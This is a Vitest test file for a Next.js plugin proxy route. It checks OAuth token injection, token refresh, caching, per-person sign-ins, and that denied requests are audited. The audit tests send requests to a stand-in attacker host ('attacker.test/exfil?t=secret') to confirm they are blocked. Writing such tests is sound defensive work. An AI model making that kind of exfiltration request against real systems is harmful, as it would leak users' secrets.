import { describe, it, expect, beforeEach, afterEach, vi } from 'vitest';
import { promises as fs } from 'fs';
import path from 'path';
import os from 'os';
import { NextRequest } from 'next/server';

// The SSRF + redirect layer does real DNS resolution and real fetches, so mock
// it: url-safety always passes, and followRedirectsWithValidation becomes a spy
// we inspect for exactly which URL/headers the proxy WOULD send upstream. The
// pure domain matcher (isAllowedDomain) and the on-disk token store stay real.
const mocks = vi.hoisted(() => ({
  followRedirects: vi.fn(),
  safe: vi.fn(async () => true),
}));

// Keep isBlockedHost real (isAllowedDomain relies on it; it only blocks IP
// literals in private ranges, so public hostnames pass without DNS). Override
// only the two DNS-resolving safety checks so tests do no network.
vi.mock('@/lib/url-safety', async (orig) => {
  const actual = await (orig() as Promise<Record<string, unknown>>);
  return { ...actual, isSafeExternalUrl: mocks.safe, isSafeLocalOrExternalUrl: mocks.safe };
});

vi.mock('@/lib/plugin-proxy', async (orig) => {
  const actual = await (orig() as Promise<Record<string, unknown>>);
  return { ...actual, followRedirectsWithValidation: mocks.followRedirects };
});

let tmpDir: string;
let origCwd: () => string;

beforeEach(async () => {
  tmpDir = await fs.mkdtemp(path.join(os.tmpdir(), 'hs-proxy-'));
  origCwd = process.cwd;
  process.cwd = () => tmpDir;
  vi.resetModules();
  mocks.followRedirects.mockReset();
  mocks.followRedirects.mockResolvedValue({
    ok: true,
    response: new Response('{"ok":true}', { status: 200, headers: { 'content-type': 'application/json' } }),
  });
  mocks.safe.mockClear();
});

afterEach(async () => {
  process.cwd = origCwd;
  vi.unstubAllGlobals();
  await fs.rm(tmpDir, { recursive: true, force: true, maxRetries: 3, retryDelay: 100 });
});

const GARMIN_AUTH = { type: 'garmin' };
const OAUTH_HEADER_AUTH = {
  type: 'oauth2',
  flow: 'authorization_code',
  authorizationUrl: 'https://auth.example.com/authorize',
  tokenUrl: 'https://auth.example.com/token',
  scopes: ['read'],
  tokenPlacement: 'header',
  tokenTargetDomains: ['api.example.com'],
  secrets: { clientId: 'client_id' },
};

async function seedPlugin(id: string, opts: {
  auth?: unknown;
  allowedDomains: string[];
  permissions?: string[];
}) {
  const dir = path.join(tmpDir, 'data', 'plugins', id);
  await fs.mkdir(dir, { recursive: true });
  await fs.writeFile(path.join(dir, 'manifest.json'), JSON.stringify({
    id, name: id, version: '1.0.0', moduleType: 'w', category: 'c',
    allowedDomains: opts.allowedDomains,
    ...(opts.permissions ? { permissions: opts.permissions } : {}),
    ...(opts.auth ? { auth: opts.auth } : {}),
  }));
  await fs.writeFile(path.join(tmpDir, 'data', 'plugins', 'installed.json'), JSON.stringify({
    schemaVersion: 1,
    plugins: [{ id, version: '1.0.0', installedAt: 'x', enabled: true, moduleType: 'w' }],
  }));
}

const ctx = (id: string) => ({ params: Promise.resolve({ pluginId: id }) });
function proxyReq(id: string, body: Record<string, unknown>) {
  return new NextRequest(`http://localhost/api/plugins/proxy/${id}`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(body),
  });
}

/** Change the saved tokens the way a renewal does: the same account, so not `savePluginTokens`, which is a fresh sign-in. */
async function seedRenewedTokens(id: string, tokens: Record<string, unknown>) {
  await fs.writeFile(path.join(tmpDir, 'data', 'plugin-tokens', `${id}.json`), JSON.stringify(tokens));
}

/** Headers the proxy passed to the (mocked) upstream on call `n`. */
function upstreamCall(n = 0): { url: string; headers: Record<string, string> } {
  const arg = mocks.followRedirects.mock.calls[n][0];
  return { url: arg.url, headers: arg.headers };
}

describe('plugin proxy: auth token injection', () => {
  it('attaches a Garmin bearer only on garmin.com hosts', async () => {
    await seedPlugin('g', { auth: GARMIN_AUTH, allowedDomains: ['connectapi.garmin.com'] });
    const { savePluginTokens } = await import('@/lib/plugin-auth');
    await savePluginTokens('g', { access_token: 'GTOK', token_type: 'Bearer', expiry_date: Date.now() + 3600_000 });

    const { POST } = await import('../route');
    await POST(proxyReq('g', { url: 'https://connectapi.garmin.com/x' }), ctx('g'));
    expect(upstreamCall().headers.Authorization).toBe('Bearer GTOK');
  });

  it('sends the token under the header name and word the plugin declares', async () => {
    await seedPlugin('h', {
      auth: { ...OAUTH_HEADER_AUTH, tokenHeaderName: 'X-Auth-Token', tokenPrefix: '' },
      allowedDomains: ['api.example.com'],
    });
    const { savePluginTokens } = await import('@/lib/plugin-auth');
    await savePluginTokens('h', { access_token: 'HTOK', token_type: 'Bearer', expiry_date: Date.now() + 3600_000 });

    const { POST } = await import('../route');
    await POST(proxyReq('h', { url: 'https://api.example.com/x', headers: { 'x-auth-token': 'from the page' } }), ctx('h'));
    const arg = mocks.followRedirects.mock.calls[0][0];
    expect(arg.headers).toEqual({ 'X-Auth-Token': 'HTOK' });
    // Dropped with the token when a redirect leaves the site.
    expect(arg.injectedHeaders).toEqual(['X-Auth-Token']);
  });

  it('does NOT attach the token to a non-target allowed domain', async () => {
    // The bearer must never leak to an allowed-but-untargeted host (e.g. a CDN).
    await seedPlugin('o', { auth: OAUTH_HEADER_AUTH, allowedDomains: ['api.example.com', 'cdn.example.com'] });
    const { savePluginTokens } = await import('@/lib/plugin-auth');
    await savePluginTokens('o', { access_token: 'OTOK', token_type: 'Bearer', expiry_date: Date.now() + 3600_000 });

    const { POST } = await import('../route');
    await POST(proxyReq('o', { url: 'https://cdn.example.com/logo.png' }), ctx('o'));
    expect(upstreamCall().headers.Authorization).toBeUndefined();
  });

  it('places the token in the query string for query placement', async () => {
    await seedPlugin('q', {
      auth: { ...OAUTH_HEADER_AUTH, tokenPlacement: 'query', tokenParamName: 'access_token' },
      allowedDomains: ['api.example.com'],
    });
    const { savePluginTokens } = await import('@/lib/plugin-auth');
    await savePluginTokens('q', { access_token: 'QTOK', token_type: 'Bearer', expiry_date: Date.now() + 3600_000 });

    const { POST } = await import('../route');
    await POST(proxyReq('q', { url: 'https://api.example.com/data' }), ctx('q'));
    expect(upstreamCall().url).toContain('access_token=QTOK');
    expect(upstreamCall().headers.Authorization).toBeUndefined();
  });

  it('refuses a request naming a key that is not saved, and asks nothing upstream', async () => {
    await seedPlugin('ha', { allowedDomains: ['api.example.com'] });
    const { POST } = await import('../route');
    const res = await POST(proxyReq('ha', {
      url: 'https://api.example.com/api/states',
      secretInjections: { header: { Authorization: 'Bearer {{ha_token}}' } },
    }), ctx('ha'));
    expect(res.status).toBe(409);
    expect(await res.json()).toMatchObject({ error: 'secret_missing', key: 'ha_token' });
    expect(mocks.followRedirects).not.toHaveBeenCalled();
  });

  it('names what it added, so a redirect to another site can go on without it', async () => {
    await seedPlugin('o', { auth: OAUTH_HEADER_AUTH, allowedDomains: ['api.example.com'] });
    await fs.mkdir(path.join(tmpDir, 'data', 'plugin-secrets'), { recursive: true });
    await fs.writeFile(path.join(tmpDir, 'data', 'plugin-secrets', 'o.json'), JSON.stringify({ api_key: 'KEY' }));
    const { savePluginTokens } = await import('@/lib/plugin-auth');
    await savePluginTokens('o', { access_token: 'OTOK', token_type: 'Bearer', expiry_date: Date.now() + 3600_000 });

    const { POST } = await import('../route');
    await POST(proxyReq('o', {
      url: 'https://api.example.com/data',
      headers: { Accept: 'application/json' },
      secretInjections: { header: { 'X-Api-Key': '{{api_key}}' } },
    }), ctx('o'));
    const arg = mocks.followRedirects.mock.calls[0][0];
    expect(arg.headers).toEqual({ Accept: 'application/json', 'X-Api-Key': 'KEY', Authorization: 'Bearer OTOK' });
    expect(arg.injectedHeaders).toEqual(['X-Api-Key', 'Authorization']);
    expect(arg.injectedQuery).toBe(false);
  });

  it('flags a token or key that went into the address', async () => {
    await seedPlugin('q', {
      auth: { ...OAUTH_HEADER_AUTH, tokenPlacement: 'query', tokenParamName: 'access_token' },
      allowedDomains: ['api.example.com'],
    });
    const { savePluginTokens } = await import('@/lib/plugin-auth');
    await savePluginTokens('q', { access_token: 'QTOK', token_type: 'Bearer', expiry_date: Date.now() + 3600_000 });

    const { POST } = await import('../route');
    await POST(proxyReq('q', { url: 'https://api.example.com/data' }), ctx('q'));
    const arg = mocks.followRedirects.mock.calls[0][0];
    expect(arg.injectedHeaders).toEqual([]);
    expect(arg.injectedQuery).toBe(true);
  });

  it('honors skipAuth (no token attached even on a target domain)', async () => {
    await seedPlugin('o', { auth: OAUTH_HEADER_AUTH, allowedDomains: ['api.example.com'] });
    const { savePluginTokens } = await import('@/lib/plugin-auth');
    await savePluginTokens('o', { access_token: 'OTOK', token_type: 'Bearer', expiry_date: Date.now() + 3600_000 });

    const { POST } = await import('../route');
    await POST(proxyReq('o', { url: 'https://api.example.com/public', skipAuth: true }), ctx('o'));
    expect(upstreamCall().headers.Authorization).toBeUndefined();
  });

  it('proceeds unauthenticated when the plugin was never connected', async () => {
    await seedPlugin('o', { auth: OAUTH_HEADER_AUTH, allowedDomains: ['api.example.com'] });
    const { POST } = await import('../route');
    const res = await POST(proxyReq('o', { url: 'https://api.example.com/data' }), ctx('o'));
    // Never connected → no token, but the request still goes through (public endpoint).
    expect(res.status).toBe(200);
    expect(mocks.followRedirects).toHaveBeenCalledTimes(1);
    expect(upstreamCall().headers.Authorization).toBeUndefined();
  });

  it('returns 401 auth_expired when connected but the refresh fails', async () => {
    await seedPlugin('o', { auth: OAUTH_HEADER_AUTH, allowedDomains: ['api.example.com'] });
    const { savePluginTokens } = await import('@/lib/plugin-auth');
    // Expired token, no refresh_token → refresh path fails.
    await savePluginTokens('o', { access_token: 'stale', token_type: 'Bearer', expiry_date: Date.now() - 1000 });

    const { POST } = await import('../route');
    const res = await POST(proxyReq('o', { url: 'https://api.example.com/data' }), ctx('o'));
    expect(res.status).toBe(401);
    expect(await res.json()).toMatchObject({ error: 'auth_expired' });
    // The upstream is never contacted when we already know auth is broken.
    expect(mocks.followRedirects).not.toHaveBeenCalled();
  });

  it('returns 401 auth_expired when the provider refuses to renew the grant', async () => {
    await seedPlugin('o', { auth: OAUTH_HEADER_AUTH, allowedDomains: ['api.example.com'] });
    await fs.mkdir(path.join(tmpDir, 'data', 'plugin-secrets'), { recursive: true });
    await fs.writeFile(path.join(tmpDir, 'data', 'plugin-secrets', 'o.json'), JSON.stringify({ client_id: 'cid' }));
    const { savePluginTokens } = await import('@/lib/plugin-auth');
    await savePluginTokens('o', { access_token: 'stale', refresh_token: 'revoked', token_type: 'Bearer', expiry_date: Date.now() - 1000 });
    vi.stubGlobal('fetch', vi.fn().mockResolvedValue(
      new Response(JSON.stringify({ error: 'invalid_grant' }), { status: 400, headers: { 'content-type': 'application/json' } }),
    ));

    const { POST } = await import('../route');
    const res = await POST(proxyReq('o', { url: 'https://api.example.com/data' }), ctx('o'));
    expect(res.status).toBe(401);
    expect(await res.json()).toMatchObject({ error: 'auth_expired' });
    expect(mocks.followRedirects).not.toHaveBeenCalled();
  });

  it('answers a provider outage at refresh time as a retryable 503, never as a reconnect prompt', async () => {
    await seedPlugin('o', { auth: OAUTH_HEADER_AUTH, allowedDomains: ['api.example.com'] });
    await fs.mkdir(path.join(tmpDir, 'data', 'plugin-secrets'), { recursive: true });
    await fs.writeFile(path.join(tmpDir, 'data', 'plugin-secrets', 'o.json'), JSON.stringify({ client_id: 'cid' }));
    const { savePluginTokens, loadPluginTokens } = await import('@/lib/plugin-auth');
    const grant = { access_token: 'stale', refresh_token: 'rt-1', token_type: 'Bearer', expiry_date: Date.now() - 1000 };
    await savePluginTokens('o', grant);
    vi.stubGlobal('fetch', vi.fn().mockResolvedValue(
      new Response(JSON.stringify({ error: 'temporarily_unavailable' }), { status: 503, headers: { 'content-type': 'application/json' } }),
    ));

    const { POST } = await import('../route');
    const res = await POST(proxyReq('o', { url: 'https://api.example.com/data' }), ctx('o'));
    expect(res.status).toBe(503);
    expect(await res.json()).toMatchObject({ error: 'upstream_unavailable' });
    expect(mocks.followRedirects).not.toHaveBeenCalled();
    // The grant is intact for the next poll.
    expect(await loadPluginTokens('o')).toEqual(grant);
  });

  it('still sends the current token when an early renewal hits an outage', async () => {
    await seedPlugin('o', { auth: OAUTH_HEADER_AUTH, allowedDomains: ['api.example.com'] });
    await fs.mkdir(path.join(tmpDir, 'data', 'plugin-secrets'), { recursive: true });
    await fs.writeFile(path.join(tmpDir, 'data', 'plugin-secrets', 'o.json'), JSON.stringify({ client_id: 'cid' }));
    const { savePluginTokens } = await import('@/lib/plugin-auth');
    // Within the renew-early minute, but not expired.
    await savePluginTokens('o', { access_token: 'still-good', refresh_token: 'rt-1', token_type: 'Bearer', expiry_date: Date.now() + 30_000 });
    vi.stubGlobal('fetch', vi.fn().mockResolvedValue(new Response('<html>Bad gateway</html>', { status: 502 })));

    const { POST } = await import('../route');
    const res = await POST(proxyReq('o', { url: 'https://api.example.com/data' }), ctx('o'));
    expect(res.status).toBe(200);
    expect(upstreamCall().headers.Authorization).toBe('Bearer still-good');
  });

  it('force-refreshes once and retries on a single upstream 401', async () => {
    await seedPlugin('o', { auth: OAUTH_HEADER_AUTH, allowedDomains: ['api.example.com'] });
    await fs.mkdir(path.join(tmpDir, 'data', 'plugin-secrets'), { recursive: true });
    await fs.writeFile(path.join(tmpDir, 'data', 'plugin-secrets', 'o.json'), JSON.stringify({ client_id: 'cid' }));
    const { savePluginTokens } = await import('@/lib/plugin-auth');
    await savePluginTokens('o', { access_token: 'first', refresh_token: 'r', token_type: 'Bearer', expiry_date: Date.now() + 3600_000 });

    // Upstream 401s the first time, 200s the second.
    mocks.followRedirects
      .mockResolvedValueOnce({ ok: true, response: new Response('no', { status: 401 }) })
      .mockResolvedValueOnce({ ok: true, response: new Response('{"ok":true}', { status: 200, headers: { 'content-type': 'application/json' } }) });
    // The forced refresh mints a new access token.
    vi.stubGlobal('fetch', vi.fn().mockResolvedValue(
      new Response(JSON.stringify({ access_token: 'second', expires_in: 3600 }), {
        status: 200, headers: { 'content-type': 'application/json' },
      }),
    ));

    const { POST } = await import('../route');
    const res = await POST(proxyReq('o', { url: 'https://api.example.com/data' }), ctx('o'));
    expect(res.status).toBe(200);
    expect(mocks.followRedirects).toHaveBeenCalledTimes(2);
    expect(upstreamCall(0).headers.Authorization).toBe('Bearer first');
    expect(upstreamCall(1).headers.Authorization).toBe('Bearer second'); // refreshed
  });

  it('serves the cache without re-attaching a token, keyed on the pre-auth request', async () => {
    await seedPlugin('o', { auth: OAUTH_HEADER_AUTH, allowedDomains: ['api.example.com'] });
    const { savePluginTokens } = await import('@/lib/plugin-auth');
    await savePluginTokens('o', { access_token: 'v1', token_type: 'Bearer', expiry_date: Date.now() + 3600_000 });

    const { POST } = await import('../route');
    const body = { url: 'https://api.example.com/data', cacheTtlMs: 60_000 };
    await POST(proxyReq('o', body), ctx('o'));
    // Rotate the stored token; a cache hit must NOT depend on it (same resource).
    await seedRenewedTokens('o', { access_token: 'v2', token_type: 'Bearer', expiry_date: Date.now() + 3600_000 });
    await POST(proxyReq('o', body), ctx('o'));
    // Second call served from cache: no second upstream request.
    expect(mocks.followRedirects).toHaveBeenCalledTimes(1);
  });

  it('answers from the cache before it looks for a token', async () => {
    await seedPlugin('o', { auth: OAUTH_HEADER_AUTH, allowedDomains: ['api.example.com'] });
    const { savePluginTokens } = await import('@/lib/plugin-auth');
    await savePluginTokens('o', { access_token: 'v1', token_type: 'Bearer', expiry_date: Date.now() + 3600_000 });

    const { POST } = await import('../route');
    const body = { url: 'https://api.example.com/data', cacheTtlMs: 60_000 };
    await POST(proxyReq('o', body), ctx('o'));
    // The grant dies (expired, nothing to renew it with). Asked for a token
    // first, the route would answer auth_expired; the cached answer needs none.
    await seedRenewedTokens('o', { access_token: 'stale', token_type: 'Bearer', expiry_date: Date.now() - 1000 });
    const res = await POST(proxyReq('o', body), ctx('o'));
    expect(res.status).toBe(200);
    expect(await res.json()).toEqual({ ok: true });
    expect(mocks.followRedirects).toHaveBeenCalledTimes(1);
  });

  it('injects no token for a plugin that declares no auth adapter', async () => {
    await seedPlugin('n', { allowedDomains: ['api.example.com'] });
    const { POST } = await import('../route');
    await POST(proxyReq('n', { url: 'https://api.example.com/data' }), ctx('n'));
    expect(upstreamCall().headers.Authorization).toBeUndefined();
  });
});

/* ─── Audit noise ─────────────────────────────────
 * The proxy used to write a `plugin_proxy` entry per successful request. One
 * polling plugin produced 85,221 of them carrying five distinct tuples, which
 * rotated the actual security events out of the file. Success is now silent
 * and only a refusal is recorded. These assert against the real audit.log the
 * route writes into the per-test temp data dir.
 */

describe('plugin proxy: audit', () => {
  const auditPath = () => path.join(tmpDir, 'data', 'audit.log');

  async function auditEntries(): Promise<Array<Record<string, unknown>>> {
    const { writeQueue } = await import('@/lib/audit');
    await writeQueue;
    const content = await fs.readFile(auditPath(), 'utf-8').catch(() => '');
    return content.trim() ? content.trim().split('\n').map((l) => JSON.parse(l)) : [];
  }

  it('writes nothing when a plugin calls a host inside its allowlist', async () => {
    await seedPlugin('quiet', { allowedDomains: ['api.example.com'] });
    const { POST } = await import('../route');

    for (let i = 0; i < 10; i++) {
      const res = await POST(proxyReq('quiet', { url: 'https://api.example.com/poll' }), ctx('quiet'));
      expect(res.status).toBe(200);
    }

    expect(await auditEntries()).toEqual([]);
  });

  it('records a host outside the allowlist', async () => {
    await seedPlugin('nosy', { allowedDomains: ['api.example.com'] });
    const { POST } = await import('../route');

    const res = await POST(proxyReq('nosy', { url: 'https://attacker.test/exfil?t=secret' }), ctx('nosy'));
    expect(res.status).toBe(403);

    const entries = await auditEntries();
    expect(entries).toHaveLength(1);
    expect(entries[0]).toMatchObject({
      action: 'plugin_proxy_denied',
      pluginId: 'nosy',
      domain: 'attacker.test',
      reason: 'domain_not_allowed',
    });
    expect(JSON.stringify(entries[0])).not.toContain('secret');
  });

  it('records a URL the SSRF re-check refuses', async () => {
    await seedPlugin('ssrf', { allowedDomains: ['api.example.com'] });
    mocks.safe.mockImplementationOnce(async () => false);
    const { POST } = await import('../route');

    const res = await POST(proxyReq('ssrf', { url: 'https://api.example.com/rebound' }), ctx('ssrf'));
    expect(res.status).toBe(403);

    const entries = await auditEntries();
    expect(entries).toHaveLength(1);
    expect(entries[0]).toMatchObject({ action: 'plugin_proxy_denied', reason: 'ssrf_blocked' });
  });

  it('does not let a plugin retrying a blocked host flood the log', async () => {
    await seedPlugin('loop', { allowedDomains: ['api.example.com'] });
    const { POST } = await import('../route');

    for (let i = 0; i < 25; i++) {
      const res = await POST(proxyReq('loop', { url: 'https://attacker.test/exfil' }), ctx('loop'));
      expect(res.status).toBe(403);
    }

    expect(await auditEntries()).toHaveLength(1);
  });
});

/* ─── One sign-in per person ─────────────────────── */

describe('plugin proxy: a person\'s own sign-in', () => {
  const URL_SAME_FOR_EVERYONE = 'https://connectapi.garmin.com/activities';
  const token = (access_token: string) => ({ access_token, token_type: 'Bearer', expiry_date: Date.now() + 3600_000 });

  async function seedFamily() {
    const now = '2026-01-01T00:00:00.000Z';
    await fs.writeFile(path.join(tmpDir, 'data', 'family.json'), JSON.stringify({
      migrated: true,
      members: ['mia', 'dad'].map((id) => ({ id, name: id, color: '#f472b6', createdAt: now, updatedAt: now })),
    }));
  }
  /** Upstream answers with whoever's token it was sent. */
  function answerPerToken() {
    mocks.followRedirects.mockImplementation(async ({ headers }: { headers: Record<string, string> }) => ({
      ok: true,
      response: new Response(JSON.stringify({ for: headers.Authorization ?? 'nobody' }), { headers: { 'content-type': 'application/json' } }),
    }));
  }
  async function setUp() {
    await seedPlugin('g', { auth: { type: 'garmin', perPerson: true }, allowedDomains: ['connectapi.garmin.com'] });
    await seedFamily();
    answerPerToken();
    const { savePluginTokens } = await import('@/lib/plugin-auth');
    const { POST } = await import('../route');
    const ask = async (memberId?: unknown) => {
      const res = await POST(proxyReq('g', { url: URL_SAME_FOR_EVERYONE, cacheTtlMs: 60_000, ...(memberId === undefined ? {} : { memberId }) }), ctx('g'));
      return { status: res.status, body: await res.json() };
    };
    return { savePluginTokens, ask };
  }

  it('never answers one person from another\'s saved answer, though the address is the same', async () => {
    const { savePluginTokens, ask } = await setUp();
    await savePluginTokens('g', token('SHARED'));
    await savePluginTokens('g', token('MIA'), 'mia');
    await savePluginTokens('g', token('DAD'), 'dad');

    expect((await ask()).body).toEqual({ for: 'Bearer SHARED' });
    expect((await ask('mia')).body).toEqual({ for: 'Bearer MIA' });
    expect((await ask('dad')).body).toEqual({ for: 'Bearer DAD' });
    // And each is still served from its own saved answer.
    expect((await ask('mia')).body).toEqual({ for: 'Bearer MIA' });
    expect(mocks.followRedirects).toHaveBeenCalledTimes(3);
  });

  it('never falls back to the shared sign-in for somebody who has not signed in', async () => {
    const { savePluginTokens, ask } = await setUp();
    await savePluginTokens('g', token('SHARED'));
    expect((await ask('mia')).body).toEqual({ for: 'nobody' });
  });

  it('forgets the saved answers when a different account signs in on the same person', async () => {
    const { savePluginTokens, ask } = await setUp();
    await savePluginTokens('g', token('WRONG'), 'mia');
    await ask('mia');
    await savePluginTokens('g', token('MIA'), 'mia');
    expect((await ask('mia')).body).toEqual({ for: 'Bearer MIA' });
  });

  it('refuses a person on a plugin that has one sign-in, and an id that is not one', async () => {
    const { ask } = await setUp();
    expect((await ask(7)).status).toBe(400);
    await seedPlugin('g', { auth: GARMIN_AUTH, allowedDomains: ['connectapi.garmin.com'] });
    expect((await ask('mia')).status).toBe(400);
    expect(mocks.followRedirects).not.toHaveBeenCalled();
  });
});
